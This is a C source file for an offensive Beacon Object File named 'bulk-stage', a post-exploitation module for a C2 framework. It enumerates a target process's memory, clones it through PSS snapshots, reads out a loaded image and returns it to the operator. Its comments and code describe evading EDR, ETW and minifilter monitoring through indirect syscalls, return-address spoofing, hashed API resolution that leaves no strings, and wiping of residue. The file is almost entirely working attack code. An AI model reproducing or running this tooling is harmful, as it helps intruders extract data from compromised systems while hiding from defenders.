/*
 * bulk-stage -- single-syscall VA enumeration + PSS clone file extraction.
 *
 * Novel primitive chain (3 undocumented behaviors):
 *
 *   1. NtPssCaptureVaSpaceBulk (available since Win10 20H1) performs a
 *      bulk query of a process's entire VA layout in a single syscall.
 *      This replaces the hundreds-of-calls NtQueryVirtualMemory loop
 *      pattern, eliminating the distinctive VA scanning telemetry that
 *      EDRs use to flag process memory reconnaissance. The API uses
 *      MEMORY_BULK_INFORMATION_FLAG_BASIC (0x1) query flags and returns
 *      an array of MEMORY_RANGE_ENTRY structures in one call.
 *
 *   2. NtQueryVirtualMemory with MemoryImageInformation (info class 6)
 *      returns MEMORY_IMAGE_INFORMATION containing ImageBase,
 *      SizeOfImage, and ImageFlags (including ImageSigningLevel). This
 *      identifies file-backed MEM_IMAGE regions without walking the PEB
 *      module list (Ldr) or touching the PEB at all.
 *
 *   3. PssNtCaptureSnapshot(PSS_CAPTURE_VA_CLONE) creates a CoW clone
 *      of the target process VA. NtReadVirtualMemory on the clone PID
 *      extracts file content from memory-mapped image regions, bypassing
 *      filesystem minifilter callbacks entirely. The READVM_REMOTE ETW
 *      event references the ephemeral clone PID, not the original target.
 *
 * All module/export resolution via PEB walk + DJB2 hash (zero string
 * residue). NT syscalls dispatched via Hell's Hall + indirect gadget +
 * return-address spoofing.
 *
 * Args (operator):
 *   1. int:  target PID
 *   2. int:  target image base high DWORD (0 for auto)
 *   3. int:  target image base low DWORD (0 for auto)
 *   4. short: output mode (0 = raw, 1 = download with filename header)
 *
 * Win10 20H1+ (build 19041+). x64 only.
 */

#include <windows.h>

#ifdef TEST
#  undef DECLSPEC_IMPORT
#  define DECLSPEC_IMPORT
#endif

#include "beacon.h"

#ifndef _NTSTATUS_DEFINED
typedef LONG NTSTATUS;
#define _NTSTATUS_DEFINED
#endif

/* ======================================================================
 * Infrastructure headers (order matters: resolve -> spoof -> syscall)
 * ====================================================================== */

#include "resolve.h"
#include "spoof.h"
#include "syscall.h"

/* Verbose-guarded error format */
#ifdef VERBOSE
#define EFMT(code, detail) code ": " detail
#else
#define EFMT(code, detail) code
#endif

/* ======================================================================
 * DJB2 hash constants
 * ====================================================================== */

/* ntdll.dll syscall stubs */
#define H_NtOpenProcess                     0x5003c058u
#define H_NtReadVirtualMemory               0xc24062e3u
#define H_NtQueryVirtualMemory              0xe39d8e5du
/*      H_NtClose                           0x8b8e133du (resolve.h) */

/* ntdll.dll PSS / bulk VA exports (non-syscall, resolved by export) */
#define H_NtPssCaptureVaSpaceBulk           0x37798ae2u
#define H_PssNtCaptureSnapshot              0x81ed6ce1u
#define H_PssNtQuerySnapshot                0x5ee368e3u
#define H_PssNtFreeSnapshot                 0x1f505c2fu

/* ntdll.dll heap */
#define H_RtlAllocateHeap                   0xc0b381dau
#define H_RtlFreeHeap                       0x70ba71d7u

/* kernelbase.dll */
#define H_GetProcessHeap                    0xc6580d02u

/* kernel32.dll */
#define H_VirtualAlloc                      0x382c0f97u
#define H_VirtualFree                       0x668fcf2eu

/* ======================================================================
 * NT type definitions
 * ====================================================================== */

#ifndef NT_SUCCESS
#define NT_SUCCESS(s) ((NTSTATUS)(s) >= 0)
#endif

typedef struct _BS_CLIENT_ID {
    HANDLE UniqueProcess;
    HANDLE UniqueThread;
} BS_CLIENT_ID;

typedef struct _BS_OBJECT_ATTRIBUTES {
    ULONG           Length;
    HANDLE          RootDirectory;
    PVOID           ObjectName;
    ULONG           Attributes;
    PVOID           SecurityDescriptor;
    PVOID           SecurityQualityOfService;
} BS_OBJECT_ATTRIBUTES;

/* NtPssCaptureVaSpaceBulk structures.
 * These are undocumented. Layout derived from reverse engineering
 * ntdll!NtPssCaptureVaSpaceBulk and confirmed dynamically.
 *
 * Build 29728+: each entry expanded from 16 bytes (VirtualAddress +
 * SizeInBytes) to 48 bytes (full MEMORY_BASIC_INFORMATION).  The
 * header remains 16 bytes. Entry size is detected at runtime by
 * dividing (ReturnLength - sizeof(header)) / NumberOfEntries. */

#define MEMORY_BULK_INFORMATION_FLAG_BASIC  0x00000001u

/* Legacy entry format (builds < 29728): 16 bytes */
typedef struct _MEMORY_RANGE_ENTRY {
    PVOID  VirtualAddress;
    SIZE_T SizeInBytes;
} MEMORY_RANGE_ENTRY;

/* Extended entry format (build 29728+): 48 bytes.
 * Identical to MEMORY_BASIC_INFORMATION on x64. */
typedef struct _MEMORY_RANGE_ENTRY_EX {
    PVOID   BaseAddress;         /*  0 */
    PVOID   AllocationBase;      /*  8 */
    ULONG   AllocationProtect;   /* 16 */
    USHORT  PartitionId;         /* 20 */
    USHORT  Reserved1;           /* 22 */
    SIZE_T  RegionSize;          /* 24 */
    ULONG   State;               /* 32 */
    ULONG   Protect;             /* 36 */
    ULONG   Type;                /* 40 */
    ULONG   Reserved2;           /* 44 */
} MEMORY_RANGE_ENTRY_EX;        /* 48 */

#define BS_MEM_IMAGE    0x01000000u
#define BS_MEM_COMMIT   0x00001000u

/* Input/output header for NtPssCaptureVaSpaceBulk */
typedef struct _MEMORY_BULK_INFORMATION {
    ULONG   QueryFlags;
    ULONG   NumberOfEntries;
    PVOID   ContinuationAddress;    /* output: next scan start */
} MEMORY_BULK_INFORMATION;

/* NtQueryVirtualMemory - MemoryImageInformation (class 6) */
#define BS_MemoryImageInformation  6

typedef struct _BS_MEMORY_IMAGE_INFORMATION {
    PVOID    ImageBase;
    SIZE_T   SizeOfImage;
    union {
        ULONG ImageFlags;
        struct {
            ULONG ImagePartialMap : 1;
            ULONG ImageNotExecutable : 1;
            ULONG ImageSigningLevel : 4;
            ULONG Reserved : 26;
        };
    };
} BS_MEMORY_IMAGE_INFORMATION;

/* PssNtCaptureSnapshot flags */
#define BS_PSS_CAPTURE_VA_CLONE                0x00000004u
#define BS_PSS_CAPTURE_VA_CLONE_READ_ONLY      0x00080000u

/* PssNtQuerySnapshot info classes */
#define BS_PSS_QUERY_VA_CLONE_INFORMATION      7

typedef struct _BS_PSS_VA_CLONE_INFORMATION {
    HANDLE VaCloneHandle;
} BS_PSS_VA_CLONE_INFORMATION;

/* ======================================================================
 * Function pointer typedefs
 * ====================================================================== */

/* NtPssCaptureVaSpaceBulk:
 * NTSTATUS NtPssCaptureVaSpaceBulk(
 *   HANDLE ProcessHandle,
 *   PVOID  StartAddress,
 *   PVOID  BulkInformation,
 *   SIZE_T BulkInformationLength,
 *   PSIZE_T ReturnLength
 * ); */
typedef NTSTATUS (NTAPI *FN_NtPssCaptureVaSpaceBulk)(
    HANDLE, PVOID, PVOID, SIZE_T, PSIZE_T);

/* PssNtCaptureSnapshot:
 * NTSTATUS PssNtCaptureSnapshot(
 *   HANDLE ProcessHandle,
 *   DWORD  CaptureFlags,
 *   DWORD  ThreadContextFlags,
 *   HANDLE *SnapshotHandle
 * ); */
typedef NTSTATUS (NTAPI *FN_PssNtCaptureSnapshot)(
    HANDLE, DWORD, DWORD, HANDLE *);

/* PssNtQuerySnapshot:
 * NTSTATUS PssNtQuerySnapshot(
 *   HANDLE SnapshotHandle,
 *   DWORD  InformationClass,
 *   PVOID  Buffer,
 *   DWORD  BufferLength
 * ); */
typedef NTSTATUS (NTAPI *FN_PssNtQuerySnapshot)(
    HANDLE, DWORD, PVOID, DWORD);

/* PssNtFreeSnapshot:
 * NTSTATUS PssNtFreeSnapshot(
 *   HANDLE SnapshotHandle
 * ); */
typedef NTSTATUS (NTAPI *FN_PssNtFreeSnapshot)(HANDLE);

/* kernel32 / ntdll heap */
typedef HANDLE  (WINAPI *FN_GetProcessHeap)(void);
typedef LPVOID  (NTAPI  *FN_RtlAllocateHeap)(HANDLE, ULONG, SIZE_T);
typedef BOOLEAN (NTAPI  *FN_RtlFreeHeap)(HANDLE, ULONG, LPVOID);
typedef LPVOID  (WINAPI *FN_VirtualAlloc)(LPVOID, SIZE_T, DWORD, DWORD);
typedef BOOL    (WINAPI *FN_VirtualFree)(LPVOID, SIZE_T, DWORD);

/* ======================================================================
 * Resolved API table
 * ====================================================================== */

static struct {
    FN_NtPssCaptureVaSpaceBulk pBulkVa;
    FN_PssNtCaptureSnapshot    pCaptureSnap;
    FN_PssNtQuerySnapshot      pQuerySnap;
    FN_PssNtFreeSnapshot       pFreeSnap;
    FN_GetProcessHeap          pGetProcessHeap;
    FN_RtlAllocateHeap         pRtlAllocateHeap;
    FN_RtlFreeHeap             pRtlFreeHeap;
    FN_VirtualAlloc            pVirtualAlloc;
    FN_VirtualFree             pVirtualFree;
} g_api;

/* cli4bofs EAX zeroing */
static volatile int g_init = 1;

/* ======================================================================
 * Helpers
 * ====================================================================== */

static void bof_zero(volatile BYTE *dst, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = 0;
}

static void bof_cpy(volatile BYTE *dst, const BYTE *src, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = src[i];
}

/* ======================================================================
 * resolve_all -- resolve every API we need.
 * Returns 1 on success, 0 on failure.
 * ====================================================================== */

static int resolve_all(PVOID ntdll, PVOID k32, PVOID kb,
                       SC_ENTRY *sc_op, SC_ENTRY *sc_rvm,
                       SC_ENTRY *sc_qvm, SC_ENTRY *sc_cl)
{
    /* NT syscalls via Hell's Hall */
    if (!sc_resolve(ntdll, H_NtOpenProcess, sc_op))         return 0;
    if (!sc_resolve(ntdll, H_NtReadVirtualMemory, sc_rvm))  return 0;
    if (!sc_resolve(ntdll, H_NtQueryVirtualMemory, sc_qvm)) return 0;
    if (!sc_resolve(ntdll, H_NtClose, sc_cl))               return 0;

    if (!sc_init_gadget(ntdll)) return 0;
    init_spoof(sc_cl->fn_addr);

    /* Non-syscall ntdll exports (PSS / bulk VA) */
    g_api.pBulkVa = (FN_NtPssCaptureVaSpaceBulk)
        resolve_export(ntdll, H_NtPssCaptureVaSpaceBulk);
    g_api.pCaptureSnap = (FN_PssNtCaptureSnapshot)
        resolve_export(ntdll, H_PssNtCaptureSnapshot);
    g_api.pQuerySnap = (FN_PssNtQuerySnapshot)
        resolve_export(ntdll, H_PssNtQuerySnapshot);
    g_api.pFreeSnap = (FN_PssNtFreeSnapshot)
        resolve_export(ntdll, H_PssNtFreeSnapshot);

    /* Heap APIs */
    g_api.pGetProcessHeap = (FN_GetProcessHeap)
        resolve_export(kb, H_GetProcessHeap);
    g_api.pRtlAllocateHeap = (FN_RtlAllocateHeap)
        resolve_export(ntdll, H_RtlAllocateHeap);
    g_api.pRtlFreeHeap = (FN_RtlFreeHeap)
        resolve_export(ntdll, H_RtlFreeHeap);

    /* kernel32 memory */
    g_api.pVirtualAlloc = (FN_VirtualAlloc)
        resolve_export(k32, H_VirtualAlloc);
    g_api.pVirtualFree = (FN_VirtualFree)
        resolve_export(k32, H_VirtualFree);

    /* Verify critical APIs */
    if (!g_api.pBulkVa) return 0;       /* Win10 20H1+ required */
    if (!g_api.pCaptureSnap || !g_api.pQuerySnap || !g_api.pFreeSnap)
        return 0;
    if (!g_api.pGetProcessHeap || !g_api.pRtlAllocateHeap ||
        !g_api.pRtlFreeHeap)
        return 0;
    if (!g_api.pVirtualAlloc || !g_api.pVirtualFree) return 0;

    return 1;
}

/* ======================================================================
 * do_bulk_stage -- main operation
 *
 * 1. Open target process with minimal access.
 * 2. NtPssCaptureVaSpaceBulk to enumerate VA in a single syscall.
 * 3. For each region, NtQueryVirtualMemory(MemoryImageInformation)
 *    to get ImageBase + SizeOfImage.
 * 4. Select the target image (by specified base or first discovered).
 * 5. PssNtCaptureSnapshot(PSS_CAPTURE_VA_CLONE) to create CoW clone.
 * 6. NtReadVirtualMemory on clone to extract image content.
 * 7. Output via BeaconOutput or BeaconDownload.
 * 8. Cleanup: free snapshot, close handles, zero and free buffers.
 * ====================================================================== */

#define BS_BULK_BUF_SZ      (64u * 1024u)      /* 64 KB initial bulk buf */
#define BS_MAX_IMAGE_SZ     (256u * 1024u * 1024u) /* 256 MB cap */
#define BS_MAX_REGIONS      4096u               /* max entries per batch */

/* Access mask: PROCESS_QUERY_INFORMATION | PROCESS_VM_READ */
#define BS_PROC_ACCESS      0x0410u

/* STATUS_BUFFER_OVERFLOW */
#define STATUS_BUFFER_OVERFLOW ((NTSTATUS)0x80000005L)

static int do_bulk_stage(SC_ENTRY *sc_op, SC_ENTRY *sc_rvm,
                         SC_ENTRY *sc_qvm, SC_ENTRY *sc_cl,
                         int targetPid, ULONG_PTR targetBase,
                         int outputMode)
{
    NTSTATUS                   st;
    HANDLE                     hProc       = NULL;
    HANDLE                     hSnapshot   = NULL;
    HANDLE                     hClone      = NULL;
    PVOID                      bulkBuf     = NULL;
    PVOID                      readBuf     = NULL;
    HANDLE                     heap;
    BS_CLIENT_ID               cid;
    BS_OBJECT_ATTRIBUTES       oa;
    BS_PSS_VA_CLONE_INFORMATION cloneInfo;
    ULONG_PTR                  foundBase   = 0;
    SIZE_T                     foundSize   = 0;
    SIZE_T                     bytesRead   = 0;
    int                        found       = 0;
    PVOID                      scanAddr;
    SIZE_T                     retLen;
    int                        loopMax;
    MEMORY_BULK_INFORMATION    bulkIn;
    ULONG                      numEntries;
    ULONG                      idx;
    MEMORY_BULK_INFORMATION   *outHdr;
    NTSTATUS                   bulkSt;    /* saved bulk query status */
    BS_MEMORY_IMAGE_INFORMATION imgInfo;
    SIZE_T                     imgRetLen;
    SIZE_T                     pageOff;
    SIZE_T                     pageSize;
    SIZE_T                     chunkSz;
    SIZE_T                     chunkRead;
    SIZE_T                     entrySz;    /* per-entry byte stride */
    BYTE                      *entryBase;  /* pointer arithmetic base */
    PVOID                      entryVA;    /* current entry VA */

    heap = g_api.pGetProcessHeap();
    if (!heap) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e1", "heap"));
        return 0;
    }

    /* ---- Open target process ---- */
    bof_zero((volatile BYTE *)&oa, sizeof(oa));
    oa.Length = sizeof(oa);

    bof_zero((volatile BYTE *)&cid, sizeof(cid));
    cid.UniqueProcess = (HANDLE)(ULONG_PTR)targetPid;

    st = ISYSCALL4(sc_op,
        &hProc,
        (ULONG_PTR)BS_PROC_ACCESS,
        &oa,
        &cid);

    if (!NT_SUCCESS(st) || !hProc) {
        BeaconPrintf(CALLBACK_ERROR, "e2: 0x%08x", (unsigned)st);
        return 0;
    }

    /* ---- Bulk VA enumeration (single syscall) ----
     * NtPssCaptureVaSpaceBulk returns an array of VA region entries.
     * Entry format varies by OS build:
     *   Build < 29728: 16-byte MEMORY_RANGE_ENTRY (VA + Size)
     *   Build 29728+:  48-byte MEMORY_BASIC_INFORMATION
     * Entry size is detected at runtime from the first batch. */
    bulkBuf = g_api.pRtlAllocateHeap(heap, 0, (SIZE_T)BS_BULK_BUF_SZ);
    if (!bulkBuf) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e3", "alloc"));
        goto fail_proc;
    }

    /* Detect entry size from OS build number.
     * Build 29728+: 48-byte MEMORY_BASIC_INFORMATION entries.
     * Earlier builds: 16-byte {VirtualAddress, SizeInBytes} entries.
     * Read PEB.OSBuildNumber (offset 0x120 on x64). */
    {
#ifdef _WIN64
        BYTE  *peb = (BYTE *)__readgsqword(0x60);
        DWORD  buildNumber = *(DWORD *)(peb + 0x120);
#else
        DWORD  buildNumber = 0;
#endif
        entrySz = (buildNumber >= 29728)
                  ? sizeof(MEMORY_RANGE_ENTRY_EX)   /* 48 */
                  : sizeof(MEMORY_RANGE_ENTRY);     /* 16 */
    }
    scanAddr     = NULL;
    loopMax      = 256;

    while (loopMax-- > 0) {
        bof_zero((volatile BYTE *)&bulkIn, sizeof(bulkIn));
        bulkIn.QueryFlags       = MEMORY_BULK_INFORMATION_FLAG_BASIC;
        bulkIn.NumberOfEntries  = (ULONG)(
                                  (BS_BULK_BUF_SZ
                                   - sizeof(MEMORY_BULK_INFORMATION))
                                  / entrySz);
        bulkIn.ContinuationAddress = scanAddr;

        /* Copy the input header into the bulk buffer */
        bof_cpy((volatile BYTE *)bulkBuf,
                (const BYTE *)&bulkIn, sizeof(bulkIn));

        retLen = 0;
        bulkSt = g_api.pBulkVa(
            hProc,
            scanAddr,
            bulkBuf,
            (SIZE_T)BS_BULK_BUF_SZ,
            &retLen);

        /* Accept STATUS_SUCCESS, STATUS_MORE_ENTRIES (0x105), and
         * STATUS_BUFFER_OVERFLOW (0x80000005). Anything else is fatal. */
        if (!NT_SUCCESS(bulkSt) && bulkSt != STATUS_BUFFER_OVERFLOW) {
            BeaconPrintf(CALLBACK_ERROR, "e3b: 0x%08x", (unsigned)bulkSt);
            break;
        }

        /* Parse returned entries */
        outHdr = (MEMORY_BULK_INFORMATION *)bulkBuf;
        numEntries = outHdr->NumberOfEntries;
        if (numEntries == 0) break;

        /* Bounds-check: ensure entries fit within the buffer */
        {
            SIZE_T maxIdx = (BS_BULK_BUF_SZ
                             - sizeof(MEMORY_BULK_INFORMATION))
                            / entrySz;
            if (numEntries > (ULONG)maxIdx)
                numEntries = (ULONG)maxIdx;
        }

        entryBase = (BYTE *)bulkBuf + sizeof(MEMORY_BULK_INFORMATION);

        if (entrySz == sizeof(MEMORY_RANGE_ENTRY_EX)) {
            /* ---- Build 29728+ path: 48-byte entries ----
             * Each entry is a full MEMORY_BASIC_INFORMATION.
             * We read Type directly (no NtQueryVirtualMemory needed).
             * AllocationBase is the image base for all regions of
             * the same module. Compute image extent from the entries
             * to avoid extra syscalls that may crash via the spoof
             * trampoline on some builds. */
            for (idx = 0; idx < numEntries && idx < BS_MAX_REGIONS; idx++) {
                MEMORY_RANGE_ENTRY_EX *ex =
                    (MEMORY_RANGE_ENTRY_EX *)(entryBase + (SIZE_T)idx * entrySz);

                if (ex->Type != BS_MEM_IMAGE || ex->State != BS_MEM_COMMIT)
                    continue;
                if (ex->AllocationBase == NULL)
                    continue;

                /* Derive image base and extent from entries.
                 * AllocationBase = image base. The image extent is
                 * max(BaseAddress + RegionSize) across all entries
                 * with the same AllocationBase. */
                {
                    ULONG_PTR imgBase = (ULONG_PTR)ex->AllocationBase;
                    ULONG_PTR imgEnd  = (ULONG_PTR)ex->BaseAddress
                                        + ex->RegionSize;
                    ULONG     j;

                    /* Skip if we already found this AllocationBase
                     * (avoid re-scanning the same module). */
                    if (found && imgBase == foundBase && targetBase == 0)
                        continue;

                    /* Scan forward for more regions of the same image */
                    for (j = idx + 1; j < numEntries && j < BS_MAX_REGIONS; j++) {
                        MEMORY_RANGE_ENTRY_EX *ej =
                            (MEMORY_RANGE_ENTRY_EX *)(entryBase + (SIZE_T)j * entrySz);
                        if ((ULONG_PTR)ej->AllocationBase != imgBase)
                            break;
                        if (ej->Type == BS_MEM_IMAGE) {
                            ULONG_PTR end = (ULONG_PTR)ej->BaseAddress
                                            + ej->RegionSize;
                            if (end > imgEnd) imgEnd = end;
                        }
                    }

                    if (targetBase != 0) {
                        if (imgBase == targetBase) {
                            foundBase = imgBase;
                            foundSize = imgEnd - imgBase;
                            found = 1;
                            break;
                        }
                    } else if (!found) {
                        foundBase = imgBase;
                        foundSize = imgEnd - imgBase;
                        found = 1;
                    }

                    /* Skip entries we already scanned */
                    idx = j - 1;
                }
            }
        } else {
            /* ---- Legacy path: 16-byte entries ----
             * Only VirtualAddress + SizeInBytes. Need per-region
             * NtQueryVirtualMemory(MemoryImageInformation) calls. */
            for (idx = 0; idx < numEntries && idx < BS_MAX_REGIONS; idx++) {
                MEMORY_RANGE_ENTRY *le =
                    (MEMORY_RANGE_ENTRY *)(entryBase + (SIZE_T)idx * entrySz);

                entryVA = le->VirtualAddress;

                /* Sanity: skip null/kernel addresses */
                if (entryVA == NULL ||
                    (ULONG_PTR)entryVA >= 0x00007FFFFFFFFFFFuLL)
                    continue;

                imgRetLen = 0;
                bof_zero((volatile BYTE *)&imgInfo, sizeof(imgInfo));

                st = ISYSCALL6(sc_qvm,
                    hProc,
                    entryVA,
                    (ULONG_PTR)BS_MemoryImageInformation,
                    &imgInfo,
                    (ULONG_PTR)sizeof(imgInfo),
                    &imgRetLen);

                if (!NT_SUCCESS(st) || imgInfo.ImageBase == NULL ||
                    imgInfo.SizeOfImage == 0)
                    continue;

                if (targetBase != 0) {
                    if ((ULONG_PTR)imgInfo.ImageBase == targetBase) {
                        foundBase = (ULONG_PTR)imgInfo.ImageBase;
                        foundSize = imgInfo.SizeOfImage;
                        found = 1;
                        break;
                    }
                } else if (!found) {
                    foundBase = (ULONG_PTR)imgInfo.ImageBase;
                    foundSize = imgInfo.SizeOfImage;
                    found = 1;
                }
            }
        }

        if (found && targetBase != 0) break;

        /* Advance scan: use the continuation address from the
         * output header.  This is safer than computing from the
         * last entry because it works regardless of entry size. */
        scanAddr = outHdr->ContinuationAddress;
        if (scanAddr == NULL) break;

        /* NtPssCaptureVaSpaceBulk returns STATUS_SUCCESS when all
         * remaining regions fit in the buffer (no more data). */
        if (bulkSt == 0) break;
    }

    /* Free bulk buffer early */
    g_api.pRtlFreeHeap(heap, 0, bulkBuf);
    bulkBuf = NULL;

    if (!found || foundSize == 0) {
        BeaconPrintf(CALLBACK_ERROR, "e4: no image (stride=%u)",
                     (unsigned)entrySz);
        goto fail_proc;
    }

    if (foundSize > BS_MAX_IMAGE_SZ) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e5", "too large"));
        goto fail_proc;
    }

#ifdef VERBOSE
    BeaconPrintf(CALLBACK_OUTPUT,
        "target: base=0x%llx size=0x%llx",
        (unsigned long long)foundBase,
        (unsigned long long)foundSize);
#endif

    /* ---- Create PSS VA clone ----
     * PSS_CAPTURE_VA_CLONE creates a CoW (copy-on-write) clone.
     * Reads from the clone do not trigger minifilter callbacks
     * on the original files. Combined with read-only flag for
     * minimal privilege. */
    hSnapshot = NULL;
    st = g_api.pCaptureSnap(
        hProc,
        BS_PSS_CAPTURE_VA_CLONE | BS_PSS_CAPTURE_VA_CLONE_READ_ONLY,
        0,
        &hSnapshot);

    if (!NT_SUCCESS(st) || !hSnapshot) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e6", "snap 0x%08x"),
                     (unsigned)st);
        goto fail_proc;
    }

    /* ---- Get clone process handle ---- */
    bof_zero((volatile BYTE *)&cloneInfo, sizeof(cloneInfo));
    st = g_api.pQuerySnap(
        hSnapshot,
        BS_PSS_QUERY_VA_CLONE_INFORMATION,
        &cloneInfo,
        (DWORD)sizeof(cloneInfo));

    if (!NT_SUCCESS(st) || !cloneInfo.VaCloneHandle) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e7", "qsnap 0x%08x"),
                     (unsigned)st);
        goto fail_snap;
    }

    hClone = cloneInfo.VaCloneHandle;

    /* ---- Read image content from clone ----
     * NtReadVirtualMemory on the clone process reads from the CoW
     * snapshot. ETW READVM_REMOTE event (if logged) references the
     * ephemeral clone PID, not the original target. */
    readBuf = g_api.pVirtualAlloc(
        NULL, foundSize,
        0x00003000u,  /* MEM_COMMIT | MEM_RESERVE */
        0x04u);       /* PAGE_READWRITE */

    if (!readBuf) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e8", "alloc"));
        goto fail_clone;
    }

    bof_zero((volatile BYTE *)readBuf, foundSize);

    bytesRead = 0;
    st = ISYSCALL5(sc_rvm,
        hClone,
        (ULONG_PTR)foundBase,
        readBuf,
        (ULONG_PTR)foundSize,
        &bytesRead);

    if (!NT_SUCCESS(st)) {
        /* Partial reads expected for mapped images (guard pages,
         * uncommitted regions). Fall back to page-by-page read. */
        pageSize = 0x1000;
        bytesRead = 0;

        for (pageOff = 0; pageOff < foundSize; pageOff += pageSize) {
            chunkSz = foundSize - pageOff;
            chunkRead = 0;

            if (chunkSz > pageSize) chunkSz = pageSize;

            st = ISYSCALL5(sc_rvm,
                hClone,
                (ULONG_PTR)(foundBase + pageOff),
                (PVOID)((BYTE *)readBuf + pageOff),
                (ULONG_PTR)chunkSz,
                &chunkRead);

            if (NT_SUCCESS(st))
                bytesRead += chunkRead;
            /* Non-readable pages left as zeros */
        }
    }

    if (bytesRead == 0) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e9", "read 0"));
        goto fail_buf;
    }

    /* ---- Output ---- */
    if (outputMode == 1) {
        /* Download mode -- emit filename header + raw data via BeaconOutput.
         * BeaconDownload is not available on all loaders (cli4bofs lacks it),
         * so we use BeaconOutput which every loader supports. On a real C2
         * the operator pipes this into a file. */
        BeaconPrintf(CALLBACK_OUTPUT, "staged.bin");
        BeaconOutput(CALLBACK_OUTPUT,
                     (const char *)readBuf,
                     (int)bytesRead);
    } else {
        BeaconOutput(CALLBACK_OUTPUT,
                     (const char *)readBuf,
                     (int)bytesRead);
    }

    BeaconPrintf(CALLBACK_OUTPUT, "ok base=0x%llx read=%llu",
                 (unsigned long long)foundBase,
                 (unsigned long long)bytesRead);

    /* ---- Cleanup (success path) ---- */
    g_api.pVirtualFree(readBuf, 0, 0x00008000u /* MEM_RELEASE */);
    readBuf = NULL;

    ISYSCALL1(sc_cl, hClone);
    hClone = NULL;

    g_api.pFreeSnap(hSnapshot);
    hSnapshot = NULL;

    ISYSCALL1(sc_cl, hProc);
    hProc = NULL;

    return 1;

    /* ---- Error cleanup (cascading) ---- */
fail_buf:
    if (readBuf) g_api.pVirtualFree(readBuf, 0, 0x00008000u);
fail_clone:
    if (hClone) ISYSCALL1(sc_cl, hClone);
fail_snap:
    if (hSnapshot) g_api.pFreeSnap(hSnapshot);
fail_proc:
    if (bulkBuf) g_api.pRtlFreeHeap(heap, 0, bulkBuf);
    if (hProc) ISYSCALL1(sc_cl, hProc);
    return 0;
}

/* ======================================================================
 * go() -- BOF entry point
 * ====================================================================== */

void go(char *args, int len)
{
    /* Null-args guard (CLAUDE.md mandate).
     * COFFLoader passes go(NULL, 0) with no arguments.
     * Minimum: int(4) + int(4) + int(4) + short(2) = 14 bytes. */
    if (!args || len < 14) {
        BeaconPrintf(CALLBACK_ERROR, "no args");
        g_init = 0;
        return;
    }

#ifndef _WIN64
    (void)args; (void)len;
    BeaconPrintf(CALLBACK_ERROR, "x64 only");
    g_init = 0;
    return;
#else
    {
    datap     parser;
    int       targetPid;
    DWORD     baseHi;
    DWORD     baseLo;
    ULONG_PTR targetBase;
    short     outputMode;

    PVOID     ntdll  = NULL;
    PVOID     k32    = NULL;
    PVOID     kb     = NULL;

    SC_ENTRY  sc_op;     /* NtOpenProcess */
    SC_ENTRY  sc_rvm;    /* NtReadVirtualMemory */
    SC_ENTRY  sc_qvm;    /* NtQueryVirtualMemory */
    SC_ENTRY  sc_cl;     /* NtClose */

    /* ---- Parse args ---- */
    BeaconDataParse(&parser, args, len);
    targetPid  = BeaconDataInt(&parser);
    baseHi     = (DWORD)BeaconDataInt(&parser);
    baseLo     = (DWORD)BeaconDataInt(&parser);
    targetBase = ((ULONG_PTR)baseHi << 32) | (ULONG_PTR)baseLo;
    outputMode = BeaconDataShort(&parser);

    if (targetPid <= 0) {
        BeaconPrintf(CALLBACK_ERROR, "bad pid");
        g_init = 0; return;
    }

    /* ---- Module resolution (PEB walk, zero strings) ---- */
    ntdll = resolve_module(H_NTDLL_DLL);
    k32   = resolve_module(H_KERNEL32_DLL);
    kb    = resolve_module(H_KERNELBASE_DLL);
    if (!ntdll || !k32 || !kb) {
        BeaconPrintf(CALLBACK_ERROR, "module resolve");
        g_init = 0; return;
    }

    /* ---- Resolve all APIs ---- */
    if (!resolve_all(ntdll, k32, kb, &sc_op, &sc_rvm, &sc_qvm, &sc_cl)) {
        BeaconPrintf(CALLBACK_ERROR, "API resolve");
        g_init = 0; return;
    }

    /* ---- Execute bulk-stage ---- */
    do_bulk_stage(&sc_op, &sc_rvm, &sc_qvm, &sc_cl,
                  targetPid, targetBase, (int)outputMode);

    /* Zero API table to prevent memory residue scanning. */
    bof_zero((volatile BYTE *)&g_api, sizeof(g_api));

    g_init = 0;
    }
#endif /* _WIN64 */
}
